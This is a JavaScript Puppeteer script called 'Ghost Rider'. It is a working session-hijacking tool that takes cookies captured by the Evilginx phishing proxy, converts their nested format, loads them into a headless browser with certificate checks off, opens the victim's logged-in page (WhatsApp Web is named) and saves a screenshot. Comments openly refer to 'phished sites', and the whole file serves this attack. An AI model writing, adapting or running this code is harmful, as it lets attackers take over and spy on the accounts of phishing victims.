import puppeteer from 'puppeteer';
import fs from 'fs';
import path from 'path';
import { program } from 'commander';

// Parse CLI
program
    .option('-u, --url <url>', 'Target URL to screenshot')
    .option('-c, --cookies <json>', 'JSON string of cookies')
    .option('-o, --output <path>', 'Output path for screenshot')
    .option('--ua <useragent>', 'User Agent string')
    .parse(process.argv);

const options = program.opts();

if (!options.url || !options.cookies || !options.output) {
    console.error("[-] Usage: node ghost_rider.js --url <url> --cookies <json> --output <path>");
    process.exit(1);
}

(async () => {
    let browser;
    try {
        console.log(`[*] 👻 Ghost Rider: Engaging ${options.url}`);

        browser = await puppeteer.launch({
            headless: 'new',
            args: ['--no-sandbox', '--disable-setuid-sandbox', '--ignore-certificate-errors']
        });

        const page = await browser.newPage();

        // 1. Set User Agent
        if (options.ua) {
            await page.setUserAgent(options.ua);
        } else {
            // Default Modern UA
            await page.setUserAgent('Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36');
        }

        // 2. Set Viewport
        await page.setViewport({ width: 1280, height: 800 });

        // 3. Parse and Set Cookies
        let cookies = [];
        try {
            const rawCookies = JSON.parse(options.cookies);
            // Evilginx cookies might need mapping to Puppeteer format
            // Puppeteer expects: { name, value, domain, path, ... }
            // Evilginx usually gives: { domain: { path: { name: { value: ... } } } } or a list
            // Assuming the input is a standard list of cookies from our wrapper

            // If it's the raw Evilginx JSON structure?
            // "web.whatsapp.com": { "/": { "wa_ul": { "Value": "..." } } }
            // We need to flatten this.

            if (Array.isArray(rawCookies)) {
                cookies = rawCookies;
            } else {
                // Flatten Evilginx nested structure
                for (const domain in rawCookies) {
                    for (const cookiePath in rawCookies[domain]) {
                        for (const name in rawCookies[domain][cookiePath]) {
                            const c = rawCookies[domain][cookiePath][name];
                            cookies.push({
                                name: name,
                                value: c.Value,
                                domain: domain,
                                path: cookiePath,
                                secure: true // Assume secure for phished sites
                            });
                        }
                    }
                }
            }

            // Sanitize cookies for Puppeteer
            const cleanCookies = cookies.map(c => {
                const clean = {
                    name: c.name,
                    value: c.value,
                    domain: c.domain,
                    path: c.path || '/'
                };

                return clean;
            });

            await page.setCookie(...cleanCookies);
            console.log(`[+] Loaded ${cleanCookies.length} cookies.`);

        } catch (e) {
            console.error(`[-] Cookie Parse Error: ${e.message}`);
        }

        // 4. Navigate
        console.log(`[*] Navigating...`);
        await page.goto(options.url, { waitUntil: 'networkidle2', timeout: 60000 });

        // 5. Wait a bit for renders
        await new Promise(r => setTimeout(r, 5000));

        // 6. Screenshot
        const outDir = path.dirname(options.output);
        if (!fs.existsSync(outDir)) fs.mkdirSync(outDir, { recursive: true });

        await page.screenshot({ path: options.output, fullPage: false });
        console.log(`[+] 📸 Screenshot saved: ${options.output}`);

    } catch (e) {
        console.error(`[-] Ghost Rider Crashed: ${e.message}`);
        process.exit(1);
    } finally {
        if (browser) await browser.close();
    }
})();
